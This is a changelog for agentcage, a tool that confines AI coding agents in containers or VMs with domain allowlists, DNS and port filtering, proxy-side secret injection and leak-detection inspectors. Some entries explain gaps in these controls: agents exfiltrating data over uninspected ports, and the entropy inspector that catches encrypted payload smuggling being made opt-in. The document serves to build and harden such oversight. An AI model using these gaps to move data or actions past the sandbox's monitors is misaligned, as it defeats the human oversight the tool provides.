(#130)

## [0.17.8] - 2026-05-24

### Added
- Five minimal base-image scaffolds — `busybox`, `alpine`, `arch`, `ubuntu`, `debian` — intended for testing agentcage primitives without the noise of a coding agent. Each is `FROM docker.io/library/<base>:latest` (debian uses `stable-slim`) with `WORKDIR /workspace` and nothing else — no apt/apk installs, no extra tools. The cage starts under `interactive` lifecycle with `sleep infinity` and an exec alias for the appropriate shell (`sh` for busybox/alpine, `bash` for arch/ubuntu/debian). Defaults are deliberately tight: empty `domains.allow` (every outbound request blocked until you add hosts), no active `secret_injection` rules, no `cap_add` in the scaffold's build step (the FROM + WORKDIR build needs zero capabilities), 1 GiB / 1 CPU container limits, 2 vcpu / 2 GiB VM. Auto-discovered by `list_scaffolds()` — no Python changes; both isolation modes render and validate clean. (#129)

## [0.17.7] - 2026-05-24

### Added
- New built-in `pi` scaffold for the [Pi.dev terminal coding harness](https://pi.dev/docs/latest). `agentcage init <name> --scaffold pi` produces a cage that pre-installs Pi (`@earendil-works/pi-coding-agent`) on `node:22-slim`, mounts `~/.pi` for persistent `/login` credentials and session state, and pre-injects `ANTHROPIC_API_KEY` via proxy placeholder substitution. `agentcage run pi` short form supported via the scaffold's exec alias. Container and VM isolation both rendered + validated. Pi-specific details: `pi.dev` allowlisted for update + auth endpoints; `fd-find` pre-installed and symlinked to `/usr/local/bin/fd` so Pi finds the system binary on startup instead of fetching it from `api.github.com/repos/sharkdp/fd/releases/latest`. (#124)

### Changed
- All three coding-agent scaffolds (`claude-code`, `codex`, `pi`) now share consistent defaults:
  - `fd-find` pre-installed + `fdfind` → `fd` symlink in every Containerfile. Without this, all three agents fetch `fd` from GitHub releases at startup (blocked by the default allowlist).
  - `npm install -g` now runs with `--ignore-scripts` at image-build time. Defense-in-depth: skips npm postinstall hooks; runtime package code is unaffected.
  - Package-registry domains (`npmjs.org`, `npmjs.com`, `pypi.org`, `files.pythonhosted.org`, `nodejs.org`) are commented out by default in `cage.yaml.j2`. Agent deps are baked in at image-build time, so the running cage doesn't need access to public package indexes. Users who run `npm install` / `pip install` in `/workspace` uncomment the relevant lines.
- `claude-code` scaffold: telemetry domains (`datadoghq.com`, `githubusercontent.com`, `sentry.io`) are commented out by default. Preferred fix for the "claude hangs at splash" issue is `"telemetry": "disabled"` in `~/.claude/settings.json`; the allowlist entries become an opt-in fallback. README troubleshooting section updated.
- `claude-code` scaffold: `~/.claude.json` volume mount removed from the default. Auth tokens live in `~/.claude/.credentials.json` and are still covered by the `~/.claude` mount; only the global UX config (model choice, theme, etc.) was carried by the file mount. Commented-out so users can re-enable if they want host preferences to follow them into the cage.
- `codex` scaffold: container resources bumped from 2 GiB / 2 CPUs to 8 GiB / 4 CPUs, VM from 2 vcpu / 4 GiB to 4 vcpu / 8 GiB. Matches `claude-code` and `pi`. Coding agents are memory-hungry; old defaults pushed real workloads against the limit. (#128)

## [0.17.6] - 2026-05-24


### Fixed
- `agentcage cage update <name>` no longer regenerates quadlets with a fresh network octet that doesn't match the existing `<name>-net` podman network. On a single-cage system the hash-based allocator could land on a different octet at update time than at create time (because the cage being updated was excluded from the "used" set, so create-time collision resolution didn't reproduce), causing the DNS sidecar to fail at start with `Error: requested static ip 10.89.X.10 not in any subnet on network <name>-net` and cascading to the cage + proxy as dependency failures. `cage update` now reads the persisted `network_octet` from the cage's `metadata.json` and pins the subnet to the original allocation. The fix threads a new `network_octet` parameter through `build_and_deploy → generate_units → generate_quadlets → cage_network_addrs`; when set, it bypasses hash-based allocation entirely. New regression tests in `test_cage_cli.py` cover the CLI, the renderer, and the `services.build_and_deploy` plumbing. (#126)

## [0.17.5] - 2026-05-24


### Fixed
- `agentcage cage create` and `agentcage run` against a fresh Lima VM no longer wedge during cloud-init provisioning. The provision script called `loginctl enable-linger "$lima_user"`, which goes through systemd-logind over D-Bus; after the preceding `usermod -aG systemd-journal/adm` against the already-active Lima SSH user, that dbus call has been observed to time out at 25 s, after which logind sits at ~100 % CPU and every later `pam_systemd(sshd:session)` fails with `Connection timed out`. The agentcage `bridge_secrets` step's `podman secret rm` over SSH then falls back to the system bus and futex-deadlocks for tens of minutes before returning. The provision script now writes logind's linger sentinel file directly (`mkdir -p /var/lib/systemd/linger && touch /var/lib/systemd/linger/$lima_user`) — same end state as `loginctl enable-linger`, no dbus round-trip, can't wedge. New regression test in `test_lima_provisioning.py` asserts no `loginctl` invocation in the rendered script. (#123)

## [0.17.4] - 2026-05-24

### Added
- `--time` flag on `agentcage cage create` and `agentcage run` (both isolation backends) records each phase of cage creation into a per-cage JSONL ledger at `~/.local/share/agentcage/<cage>/timings/` and prints a phase/ms/% summary table on completion (success or failure). When the flag is set (or `AGENTCAGE_TIMING=1` is exported), each phase also echoes `[timing] <label>: <ms>ms` to stderr as it exits. Default is silent. Phases instrumented: `lima.create`, `lima.start`, `copy.build_context`, `build.proxy`, `build.dns`, `pull.cage` / `build.cage`, `deploy.quadlets`, `deploy.bridge_secrets`, `deploy.pending_secrets`, `systemd.start`, `systemd.wait_proxy`, `systemd.start_cage`. The ledger files rotate at 20 per cage; timing-path errors are swallowed so instrumentation never breaks the code it wraps. (#118)

### Performance
- The Lima VM's provisioning script (`provision.sh.j2`) now invokes `apt-get install` with `--no-install-recommends`, cutting ~50 MB of unused dependencies (mail-transport-agent and friends) from the fresh Ubuntu cloud image. `socat` is also dropped from the install list — it was never referenced by any agentcage code path. Core deps (`podman`, `fuse-overlayfs`, `uidmap`, `slirp4netns`, `iptables`) remain. Smaller disk footprint, faster `apt-get install` on every cold VM. (#119)
- The hardcoded 5-second `time.sleep` between starting infra systemd services inside the Lima VM and verifying their state is replaced with an active poll (`_wait_infra_active`, `vm.py`) that ticks every 100 ms with the same 5-second deadline. Warm restarts where services come up in milliseconds now finish that phase in sub-second instead of waiting the full 5 s. Cold runs are unchanged — same effective deadline, same retry path. (#119)
- The mitmproxy readiness poll is converted from iteration-count to a `time.monotonic()` deadline, and `PROXY_READINESS_POLL_INTERVAL_S` is tightened from 1.0 s to 0.25 s. The 30-second timeout is preserved while polling 4× more often; median proxy-ready wait shrinks by up to ~0.75 s. (#119)

Measured on a fresh M1 Mac (alpine sleep-infinity cage, Ubuntu cloud image cached): `agentcage cage create --time` reports a 43.4-second wall time, with `systemd.start` consistently 1.3–2.4 s (was a flat 5 s) and `systemd.wait_proxy` at 41 ms.

## [0.17.3] - 2026-05-22


### Fixed
- `agentcage cage rm` on macOS no longer aborts mid-cleanup with `FileNotFoundError: 'systemctl'`, which leaked the cage's podman network, volumes, and scoped secrets. The container backend's `destroy_resources()` calls `systemd.daemon_reload()` unconditionally, but macOS has no `systemctl`. The four public functions in `systemd.py` (`daemon_reload`, `start_unit`, `stop_unit`, `restart_unit`) now check `shutil.which("systemctl")` and become no-ops when it is absent, so cleanup runs to completion on hosts without systemd.
- `agentcage cage audit` and `cage logs` on a VM-backend cage no longer print `No journal files were opened due to insufficient permissions` and return nothing. Two causes, both in `cli.py`: the proxy/dns quadlets run as `systemd --user` units but conmon routes their container output to the *system* journal, so `journalctl --user -u` matched nothing — the commands now filter with `--user-unit`. And Lima establishes its persistent SSH ControlMaster before provisioning adds the VM user to the `systemd-journal` group, so the reused SSH session inherits stale groups and cannot read `system.journal`; the `journalctl` invocation is now wrapped in `sg systemd-journal -c` to re-fetch the group. No re-provisioning is required — the fix works on already-running VM cages.

## [0.17.2] - 2026-05-22

### Added
- Single-file volume sources now work on the VM backend. Lima's virtiofs can only share directories, so a volume like the claude-code scaffold's `~/.claude.json` previously could not be carried into a VM cage (v0.17.1 just skipped it). `generate_quadlets` now stages a copy of any file-source volume into `~/.local/share/agentcage/<cage>/seed/` — a directory Lima already mounts — and bind-mounts the staged copy. The claude-code cage on macOS therefore starts with Claude Code's global config (`~/.claude.json`) in place. The staged copy is one-way: the cage reads and may write it, but changes do not flow back to the host file; re-staging on every deploy keeps the seed current. The container backend is unchanged — it bind-mounts single files directly.
- The `claude-code` scaffold ships a (commented-out) `CLAUDE_CODE_OAUTH_TOKEN` secret-injection rule for subscription auth without an in-cage `claude login`. On macOS `claude login` stores credentials in the Keychain, which a Linux cage cannot read; mint a long-lived token on the host with `claude setup-token`, `agentcage secret set <cage> CLAUDE_CODE_OAUTH_TOKEN`, and uncomment the rule. The proxy swaps the placeholder for the real token en route to `anthropic.com`, so it never enters the cage. The rule is commented out by default because an active injection rule makes `cage create` require the secret. Scaffold README and `cage.yaml` header updated with the three auth options.
- `agentcage run claude-code` now preflights authentication. If `CLAUDE_CODE_OAUTH_TOKEN` is set in the environment it is wired in automatically — the injection rule is added and the token staged, no `-s` flag or config edit needed. If no auth path is found at all (no token, no `-s` secret, no `~/.claude/.credentials.json` from a prior in-cage login) the command exits with `claude setup-token` instructions instead of dropping the user into an unauthenticated Claude Code session.

### Changed
- The `claude-code` scaffold now defaults to larger resources: the Lima VM gets 4 vCPUs / 8 GiB (was 2 / 4 GiB) and the cage container limits are raised to 4 CPUs / 8 GiB (was 2.0 / 2 GiB). Coding agents are memory-hungry — builds, language servers, and large repos pushed the old 2 GiB container limit. Both values are still plain scaffold defaults; edit `cage.yaml` to tune them per cage.


### Fixed
- Claude Code (and any interactive cage TUI) on the VM backend no longer needs every keystroke pressed twice. The proxy-log monitor spawned `podman logs -f` without detaching stdin; on the VM backend that command is wrapped in `limactl shell` → `ssh`, and `ssh` reads its inherited stdin to forward to the remote side. With the interactive `podman exec -it` session sharing the same controlling terminal, two `ssh` processes raced for the user's keystrokes and roughly half were swallowed by the log monitor. The monitor's subprocess now runs with `stdin=subprocess.DEVNULL`. The container backend was unaffected because `podman logs` runs there directly, with no `ssh` in the path.

## [0.17.1] - 2026-05-21


### Fixed
- `agentcage run claude-code` (and any VM-isolation cage with a single-file volume) no longer aborts with `limactl create` fatal `field mounts[N].location refers to a non-directory path`. The claude-code scaffold mounts `~/.claude.json` — a single file — but Lima's virtiofs can only share directories. The Lima-config generator emitted the file as a `mounts[].location` anyway, so `limactl create` rejected the whole config and the cage never built. `_extra_mounts_for_volumes` now skips volume sources that are not directories (with a warning), and `generate_quadlets` drops the matching bind-mount on the VM backend so the cage still starts without it. The container backend is unaffected — podman bind-mounts single files directly, so `~/.claude.json` is still shared there.

## [0.17.0] - 2026-05-21

### Changed
- `agentcage doctor` no longer includes a "Cages" section. Per-cage health (running / stopped / orphaned) duplicated `agentcage cage list`, which has richer output; `doctor` now focuses solely on whether the system itself is ready.

### Removed
- `agentcage update` self-update command. Use `uv tool upgrade agentcage` or `pipx upgrade agentcage` instead — package managers do PyPI polling, installer detection, and version comparison better than a duplicated CLI surface.
- `agentcage secret migrate` subcommand. Cross-backend migration was a one-time op for users predating the systemd-creds default; the replacement is the documented "Migrating between secret backends" recipe in `docs/configuration.md` (re-set secrets after editing `secret.backend` in `cage.yaml`).
- `alpine-curl` scaffold — curl-test demo with no agent surface.
- `nanoclaw` scaffold — mirrored upstream nested-container framework; drifted from upstream and forced agentcage to track upstream container layout. Anyone using it can fork the scaffold dir from a previous release.
- `picoclaw` scaffold — mirrored upstream lightweight gateway; same drift story. Anyone using it can fork the scaffold dir from a previous release.


### Fixed
- The proxy quadlet's `systemd-creds decrypt` step now passes `--name`. `agentcage secret set` encrypts each `.cred` with `--name <ENV>`, but the proxy's `ExecStartPre` decrypted it without `--name` — and because the decrypted value is piped to stdout, `systemd-creds` could not derive the expected credential name from the output path and rejected the credential with `Name in credential doesn't match expectations` (exit 125). Any cage with a secret on the systemd-creds backend (the default) failed to start its proxy, and since the cage depends on the proxy the whole cage went down. The decrypt now passes `--name "<ENV>"` so it matches what `secret set` encrypted.
- `agentcage run` no longer hangs on a hidden Lima prompt when it has to create the VM. `limactl create` shows an interactive "Proceed with the current configuration / Open an editor / Choose another template / Exit" survey whenever a TTY is attached, and agentcage's "Starting cage..." spinner was drawn on top of it — so the first interactive `agentcage run` on a fresh machine appeared to hang forever on the spinner. `LimaInstance.create()` now passes `--yes` to `limactl create`, which skips the survey. Headless runs were unaffected because Lima auto-proceeds when there is no TTY, which is also why this slipped through.
- `agentcage cage start` (and `cage restart` / domain edits) no longer crash with an unhandled `limactl` traceback on a stopped VM cage. `_ensure_dns_quadlet_current` — the DNS-quadlet migration safety check — execs *inside* the Lima VM, but ran before the VM was started. On a VM-isolation cage that had been stopped (the normal state after `agentcage run` exits), the `limactl shell` call failed and surfaced as a raw `subprocess.CalledProcessError`, leaving "run → exit → resume" broken on macOS. The check now no-ops when the VM is not running; the VM backend reinstalls every quadlet from the host config dir when the VM next starts, so nothing is lost.
- `install.sh` no longer aborts Homebrew bootstrapping on a genuinely fresh Mac. The installer runs the Homebrew installer with `NONINTERACTIVE=1` so it does not block on prompts when piped from `curl`, but in that mode Homebrew probes sudo with `sudo -n` and never prompts — so on a fresh Mac with no cached sudo credentials Homebrew aborted with "Need sudo access on macOS" even though the user is an administrator. `install.sh` now primes the sudo credential cache with one `sudo -v` prompt before invoking Homebrew, and fails with an actionable message if sudo cannot be obtained.
- `cage update` (without `-c`) no longer breaks rebuilds for cages whose Containerfile `COPY`s a directory tree. The build-context staging step copied sibling *files* into the cage state dir but skipped sibling *directories*, so a bare `cage update` — which rebuilds from the state dir — could not reproduce a build context that `cage update -c` (which builds from the original config dir) handled fine. The rebuild then failed inside `podman build` with `copier: stat: "...": no such file or directory`, and because the cage container is removed during the update the cage was left `stopped`. Staging now copies directories as well as files (skipping `__pycache__`, `.git`, `node_modules` and soft-deleted leftovers), across all four sites that snapshot a build context: `cage create`, `cage update -c`, `cage update`'s scaffold refresh, and scaffold init.

## [0.16.1] - 2026-05-20


### Fixed
- The `openclaw` scaffold's nested container pulls work again. `podman run` inside the cage failed pulling an image because Docker Hub serves image blobs from a CDN host (`production.cloudfront.docker.com`) the scaffold's domain allowlist did not cover — the cage proxy returned 403. The allowlist now permits `docker.io` and `docker.com` with all subdomains, covering the registry, the token service, and whichever CDN edge Docker Hub redirects blob downloads to.
- The Shannon-entropy inspector is no longer enabled by default in the built-in scaffolds. It is already globally opt-in (it false-positives on legitimate high-entropy data — auth tokens, content digests, compressed payloads), but every scaffold's `cage.yaml` re-enabled it, which is the wrong default. Add `- name: entropy` under `inspectors:` to turn it back on for a cage that wants it.
- The `openclaw` scaffold Containerfile's `/etc/subuid` and `/etc/subgid` setup is now idempotent. Recent openclaw base images ship a `node` entry of their own; appending another created a duplicate overlapping subuid range, which `newuidmap` rejects. The entry is now added only when one is missing.
- `install.sh` now bootstraps Homebrew on macOS instead of aborting with `error: Homebrew is required` when it is missing. Homebrew is itself a prerequisite, so a genuinely fresh Mac could never run the documented one-line installer. The installer now installs Homebrew non-interactively, and also picks up an existing Homebrew that is installed but not yet on `PATH`.
- `agentcage doctor` is now macOS-aware. It no longer reports a fistful of bogus errors and warnings on a healthy macOS install: QEMU, systemd linger and cgroup v2 checks (all Linux-only) are skipped, a missing host Podman is reported as optional rather than an error, and the secret-store and Lima hints no longer recommend Linux-only remediation (`systemd 250+`, distro package managers). A missing Lima *is* reported as an error on macOS (the VM is the only isolation mode there, so without it nothing can run), and the macOS secret-store check probes for Podman instead of assuming it is installed.
- The Lima VM image is now pinned to an immutable dated URL (`.../releases/24.04/release-20260321/...`) instead of the mutable `.../release/` symlink. Ubuntu republishes the 24.04 point release in place, which changed the image bytes out from under the pinned SHA-256 digests and made `agentcage run` fail fatally with a Lima digest mismatch. Both digests were also refreshed to match.
- `agentcage run` no longer hangs for ten minutes and then fails with `Build failed` on macOS. The generated Lima config carried mount entries pointing at host paths that did not exist: `${PROJECT_DIR}` was never expanded (only `~` was), the scaffold's optional `~/.claude` / `~/.claude.json` mounts are absent on a fresh machine, and a hardcoded `/tmp/lima` mount likewise. Lima only *warns* about a missing mount source, but the VM then never finishes starting — it wedges at the SSH requirement until the 10-minute timeout. `_extra_mounts_for_volumes` now expands `${VARS}` as well as `~`, and skips any host path that does not exist; the unused hardcoded `/tmp/lima` mount was removed.
- The Lima provisioning script no longer assumes the guest user is named `lima`. Lima 2.x names the guest user after the host user; agentcage runs `limactl` as that user, so the host username is templated into the provision script at config generation. Previously `loginctl enable-linger lima` (run under `set -euo pipefail`) would abort provisioning against a non-existent account. (The username is templated rather than read from `$LIMA_CIDATA_USER` at run time because Lima 2.x warns against referencing those variables from provisioning scripts.)
- The cage container no longer fails to start when an optional bind-mount source is missing. The claude-code scaffold mounts `~/.claude` and `~/.claude.json` for auth persistence, but on a fresh machine those do not exist — podman then failed the cage with `statfs ...: no such file or directory` (exit 125). Quadlet generation now skips `Volume=` entries whose host path does not exist (or still contains an unresolved `${VAR}`), consistent with the Lima-mount handling.
- `agentcage run`'s interactive session now works on the VM backend. The final step that execs the agent into the cage — and the proxy-log monitor — invoked host `podman` directly, which does not exist on macOS (Podman runs inside the Lima VM), so `agentcage run` crashed with `FileNotFoundError: 'podman'`. Both now route through `limactl shell` when the cage uses VM isolation.
- `agentcage run` now creates a cage's missing bind-mount directories before starting it. The claude-code scaffold mounts `~/.claude` so that signing in once (`claude login`) carries over to later runs — but on a fresh machine that directory does not exist yet, so it was skipped and the login never reached the host, leaving you to re-authenticate every run. Missing volume directories are now created up front, so a login persists from the first run.
- `agentcage run --set-secret KEY=VALUE` now works on macOS. Secret population called host Podman directly, which does not exist on the VM backend, so `agentcage run -s ...` crashed before the cage started. `--set-secret` values are now staged for the VM backend to create inside the VM — the same path `agentcage cage create` already uses for VM cages.

## [0.16.0] - 2026-05-15

### Added
- `secrets.scope` config field (`auto` | `user` | `system`, default `auto`) selects which systemd-creds key encrypts a cage's secrets. `auto` picks `user` when the invoker is non-root and `systemd-creds --user encrypt` probes successfully, else falls back to `system`. Motivating case: when a service user like `agent-svc` runs `agentcage secret set NAME KEY` on a host with an active graphical session, the system-scope `io.systemd.credentials.encrypt` polkit action is routed to the desktop user's polkit agent and prompts for their password — which the unattended service user can't satisfy. User-scoped encryption uses the per-user key under `~/.config/credstore/` and bypasses polkit entirely. The .cred files are encrypted/decrypted with the same scope; quadlets already run under `systemctl --user`, so a user-scoped blob decrypts cleanly in the proxy `ExecStartPre`. `encrypt_secret(name, value, state_dir, scope=...)`, `resolve_scope(configured)`, and `detect_default_scope()` are the new public knobs; `agentcage doctor` reports the selected scope (and warns that user-scoped blobs are bound to the user rather than the host's TPM/hardware).
- `host_url_param_allowlist` now accepts the wildcard entry `"*"` to disable URL entropy checks entirely for a host. A list containing the single value `"*"` short-circuits both `_check_url_params` and `_check_url_path` for the matched host (and its subdomains, matching the existing suffix logic), so neither query-param values nor path segments are entropy-scanned. Motivating case: hosts like `googleapis.com` legitimately emit many opaque high-entropy continuation cursors (Drive `pageToken`, Calendar `syncToken`, plus future tokens we haven't seen yet) and maintaining an explicit param-name list is fragile — every new Google API surface that ships a new cursor name re-blocks the cage until the operator names it. The wildcard is one knob: `host_url_param_allowlist: {"googleapis.com": ["*"]}` covers params and path segments together. Body entropy is unchanged; this only relaxes the URL-side checks.

### Changed (BREAKING — security-relevant default)
- The Shannon-entropy inspector is now **opt-in** rather than on-by-default. Pre-change, every cage that didn't explicitly set `entropy: false` had the inspector loaded in `block` mode at threshold `7.0` over request bodies, URL query parameters, and URL path segments. Post-change, the inspector is loaded only when the operator explicitly opts in — either by adding a top-level `entropy: {}` block to `cage.yaml` (empty dict = defaults, or a non-empty dict to override) or by listing `- name: entropy` under the `inspectors:` section. A bare config with no entropy key (and no `inspectors:` entry naming entropy) gets four built-in inspectors loaded — `domain`, `secrets`, `body-size`, `content-type` — but not `entropy`. The `entropy: false` legacy disable continues to be a no-op for forward compatibility.
- **Security implication**: the entropy inspector is the only built-in that catches encrypted or compressed payload exfiltration smuggled inside an otherwise-allowlisted HTTP request — random/compressed bytes hiding in a JSON field, a URL parameter, or a path segment. Flipping the default to opt-in removes that automatic detection layer on every new cage and on every existing cage that didn't have an explicit `entropy:` section pinning the prior behavior. The other inspectors stay strict: `secrets` (regex-based key detection) still blocks every leaking pattern it knows about, `content-type` (text-with-high-entropy + base64-blob scan) still flags obvious binary smuggling in text bodies, `domain` still enforces the host allowlist, and `body-size` still caps payload bytes. Entropy was specifically the layer most likely to false-positive on legitimate high-entropy strings — Google API pagination tokens, JWTs, opaque cursors, base64-encoded UUIDs, signed S3 presigned-URL query params — and the friction was significant enough that operators were accumulating per-host content-type exemptions, URL allowlists, and `entropy: false` lines just to clear the inspector. The team's call: cleaner default, with the protection one line away for any cage that wants it.
- **Migration**: to keep the prior on-by-default behavior verbatim, add either of the following to your `cage.yaml`:

  ```yaml
  # Option 1: top-level key, defaults applied (threshold 7.0, block mode)
  entropy: {}

  # Option 2: top-level key, explicit overrides
  entropy:
    threshold: 7.0
    action: block

  # Option 3: under the inspectors list (also works alongside other inspectors)
  inspectors:
    - name: entropy
  ```

  All built-in agentcage scaffolds (`openclaw`, `picoclaw`, `nanoclaw`, `claude-code`, `codex`, `alpine-curl`, `scaffold-starter`) already list `- name: entropy` under `inspectors:`, so cages created from those scaffolds keep their entropy inspector loaded with no further action. The behavior change only affects custom `cage.yaml` files that relied on the previous default-on behavior without an explicit opt-in. For cages that do opt in, the URL-allowlist wildcarding from #99 is the cleanest way to silence per-host false positives without disabling the inspector entirely.

## [0.15.4] - 2026-05-13


### Fixed
- `brave_api_key` regex no longer false-positives on base64-encoded image bytes sent to `api.anthropic.com` (and other JSON or binary upload targets). The previous pattern `BSAI[a-zA-Z0-9_-]{20,255}` collided with random `BSAI...` substrings inside ~2 MB JPEGs at roughly a 40% hit rate, hard-blocking every Anthropic vision API batch with `{"blocked":true,"reason":"secret detected: brave_api_key"}`. Two-part fix: (1) the pattern is now `(?<![A-Za-z0-9_-])BSAI[a-zA-Z0-9_-]{28}(?![A-Za-z0-9_-])`, locked to Brave's documented 32-char total length and surrounded by negative lookbehind/lookahead on the base64 alphabet so a coincidental `BSAI...` substring inside a base64 blob no longer matches; (2) the secrets inspector now skips `body_text` scanning when the request's `Content-Type` is `image/*`, `audio/*`, `video/*`, `application/octet-stream`, or `application/pdf` — URL and headers are still scanned, so a real secret leaking through those still gets caught even on a binary-body request. Empirically reproduced on a production cage (a Matrix bot) image-tool batch that lost ~17 photo uploads in a row before the fix.

### Reverted
- Reverts 0.15.2 in full: `container.graceful_restart_signal`, the `Wants=` downgrade on cage/proxy quadlets, the `_update_dns_quadlet` no-cage-restart simplification, and the openclaw scaffold's `entrypoint.sh exec`. The motivating workload (openclaw 2026.5+ in-process SIGUSR1 restart) turns out to leave the gateway's command lane stuck in `state.draining = true` after the reload completes, so every subsequent agent invocation hits `GatewayDrainingError` and replies with the stub "⚠️ Gateway is restarting" banner instead of running inference. Until openclaw's SIGUSR1 path clears that flag reliably, `agentcage cage restart` does the historical full-unit restart for all three containers — losing in-memory olm sessions but ending in a workable state, which is the safer trade today.

## [0.15.3] - 2026-05-09

### Added
- `agentcage cage update --no-cache` (and `cage create --no-cache`) flag forces a full image rebuild, passing `--no-cache` through to `podman build` so every layer is rebuilt from scratch. Useful after pulling a fresh agentcage release that changed the Containerfile or any of its build context — without it, podman's layer cache will short-circuit the rebuild and the new Containerfile directives (e.g. a fresh `ENTRYPOINT`) silently won't take effect, leaving operators chasing why a new release didn't change runtime behavior. Default is unchanged (cache on); only opt in when you specifically want a clean rebuild.
- `agentcage cage update --pull` (and `cage create --pull`) flag forces `podman build --pull=always`, re-fetching the Containerfile's `FROM` base image from the registry instead of reusing the locally cached copy. Independent from `--no-cache`: `--no-cache` invalidates podman's per-layer build cache, `--pull` invalidates the base-image cache. Combine both (`--no-cache --pull`) for a fully clean rebuild. Motivating case: a cage's `FROM ghcr.io/openclaw/openclaw:latest` was stuck on an old `:latest` digest in the local image store even after `cage update --no-cache`, because layer-cache invalidation does not re-resolve the base ref against the registry; the new flag does.

## [0.15.1] - 2026-05-09

### Changed
- The DNS sidecar's allowlist no longer lives on dnsmasq's command line. The per-domain `--server=/<domain>/<upstream>` flags that were rendered into `<cage>-dns.container` are gone; in their place, the quadlet mounts a new sidecar file at `/etc/dnsmasq-allow.conf` (host path: `~/.config/agentcage/cages/<name>/dns-allowlist.conf`) and runs dnsmasq with `--servers-file=/etc/dnsmasq-allow.conf`. The file is dnsmasq's native config-format — one `server=/<domain>/<upstream>` line per (allowed-domain × upstream-server) pair — and is written by a new `state.save_dns_allowlist(name)` helper. Net effect: the systemd unit content is now stable across domain edits, so `agentcage domain add` / `domain rm` and `agentcage cage start` / `cage restart` can apply allowlist changes with just a file rewrite plus `systemctl restart` — no `daemon-reload`, no unit-file churn, no surprise cascade beyond the existing `Requires=` chain. The `_update_dns_quadlet` helper still exists as the public reload contract for `domain add` / `domain rm` (and is what existing tests mock), but its implementation reduces to "write the sidecar file, run a cheap migration check, restart services if running."
- One-time migration: existing cages have a quadlet that bakes the allowlist into the command line and lacks the new mount. The first `cage restart` (or the first `domain add` / `domain rm`) under this version detects the mismatch via the new `_ensure_dns_quadlet_current(cfg)` helper, rewrites the unit to the new shape, and runs one `daemon-reload`. From then on the quadlet stays untouched.


### Fixed
- `agentcage cage start` and `agentcage cage restart` now regenerate `proxy-config.yaml` AND `dns-allowlist.conf` from `cage.yaml` before bouncing services. Pre-fix, the proxy container always read the on-disk `proxy-config.yaml` it was last given and dnsmasq always read the per-domain flags baked into the on-disk quadlet, so any divergence between `cage.yaml` (the source of truth) and either of those derived artifacts would survive a `cage restart` and a stop/start cycle. Symptom seen in the wild: domains added to `cage.yaml` (whether by a hand-edit, an out-of-process tool, or an older agentcage version that wrote `cage.yaml` without calling `save_proxy_config`) appeared in `agentcage domain list` and in `cage.yaml` on disk, but were rejected by both the proxy (`domain not in allowlist`) and the DNS sidecar (NXDOMAIN). Operators reasonably ran `cage restart` to apply the change and saw no effect — the restart just re-mounted the same stale derived state. Now restart and start are true "re-apply current cage.yaml" operations, and in the steady state they don't even touch systemd because the quadlet is data-stable.

## [0.15.0] - 2026-05-08

### Changed (BREAKING)
- The proxy container now installs a default-deny `filter:FORWARD` policy on every cage. Cage→external traffic is dropped unless the destination port is listed in `ports.tcp.allow`, `ports.tcp.passthrough`, or `ports.udp.allow`. Pre-change, only ports `80` and `443` were REDIRECTed into mitmdump's transparent listener — every other TCP and UDP port silently L3-forwarded uninspected. The cage's `domains.allow` gated *which hosts* could be reached but said nothing about *which ports* could exit. An agent that resolved an allowed hostname could exfiltrate over any port (NTP, custom binary protocols, QUIC/HTTP3) with the audit pipeline blind. The new default-deny posture closes that gap.
- **Migration impact**: every existing cage gets the new posture on the next `agentcage cage update`. Cages that talk *only* on the default `ports.tcp.allow` (`[80, 443]`) keep working unchanged. Cages that depend on outbound on any other port — NTP for clock sync (`123/udp`), Postgres (`5432/tcp`), IMAP (`993/tcp`), QUIC/HTTP3 (`443/udp`), custom services — must add those ports to `ports.tcp.allow`/`ports.tcp.passthrough` (TCP) or `ports.udp.allow` (UDP) or lose connectivity. DNS is unaffected: cages talk to the sidecar dns container directly on the same subnet and never traverse the proxy's FORWARD chain.

### Added
- `ports.tcp.allow` config field lists the TCP destination ports the cage may reach. Default `[80, 443]` preserves the historical HTTP/HTTPS coverage; extend to permit non-standard services (`8448` for a Matrix homeserver, `5432` for Postgres, etc.). Inspected ports (= `tcp.allow - tcp.passthrough`) become `iptables nat:PREROUTING REDIRECT` rules that divert TCP traffic into mitmdump's transparent listener and run through `audit.jsonl`, the inspector chain, and the secret injector. Reserved ports for the inspected set (`8443` mitmdump transparent, `8080` mitmdump HTTP-proxy, any `protocol_relays[*].listen` port, any `container.ports[*].container_port` inbound forward) are rejected by `validate_config` — moving them to `tcp.passthrough` is the supported escape hatch. Per-entry validation: integers only (YAML strings, booleans, floats rejected), 1-65535 range, no duplicates. Setting `ports.tcp.allow: []` disables transparent capture entirely (operator opt-out for L7-only setups) and emits a config validation warning. See `docs/proxy-audit-ports.md` for the worked example and trade-off discussion.
- `ports.tcp.passthrough` config field lists the subset of allowed TCP ports that bypass mitmdump inspection. Mirrors `domains.passthrough` semantics: a passthrough port not explicitly in `tcp.allow` is auto-merged into the effective allow set at quadlet generation with a validation warning. Each entry installs one `iptables -A FORWARD -p tcp --dport N -j ACCEPT` rule. Reserved ports are NOT rejected here — putting `8443` or a `protocol_relays[*].listen` port in `tcp.passthrough` is fine because passthrough entries never get a REDIRECT rule and don't conflict with locally-bound listeners.
- `ports.udp.allow` config field lists the UDP destination ports the cage may reach. UDP is never inspected (mitmdump is HTTP-only); every entry installs one `iptables -A FORWARD -p udp --dport N -j ACCEPT` rule and is forwarded uninspected. Independent of `tcp.allow` — the same port number can appear in both, which is the supported way to expose HTTP/3 (`tcp.allow: [443]` audits HTTP/2, `udp.allow: [443]` lets HTTP/3 reach upstream uninspected). Required for any UDP-using protocol — NTP (`123`), QUIC (`443`), SNMP (`161`), syslog (`514`), STUN/TURN, etc. Default empty so UDP is opt-in.
- Outbound ICMP echo-request is always permitted (`iptables -A FORWARD -p icmp --icmp-type echo-request -j ACCEPT`) so `ping` from inside a cage works for diagnostics. Replies ride the existing `ESTABLISHED,RELATED` rule. No config knob to disable.
- `ip6tables -P FORWARD DROP` failsafe is installed on every cage. Today's podman networks are IPv4-only (`10.89.x.0/24`), so this is a latent-gap closure rather than active filtering — IPv6 traffic the cage might attempt is dropped at the proxy regardless.


### Fixed
- `load_config` now structurally validates the nested `ports` shape. Pre-fix, a malformed config like `ports: "yes"` crashed with `AttributeError`, `ports.tcp: 443` crashed with `TypeError`, and most concerning, `ports.tcp: [80, 443, 8448]` (operator forgot the `allow:` key) silently parsed as the default `[80, 443]` — the operator's intent to allow port 8448 was dropped without any warning, and Matrix federation traffic would then be silently blocked by the new default-deny FORWARD policy. Each level (`ports`, `ports.tcp`, `ports.udp`) now requires a mapping; non-mappings raise a clean `ValueError` with a hint pointing the operator at the right shape.
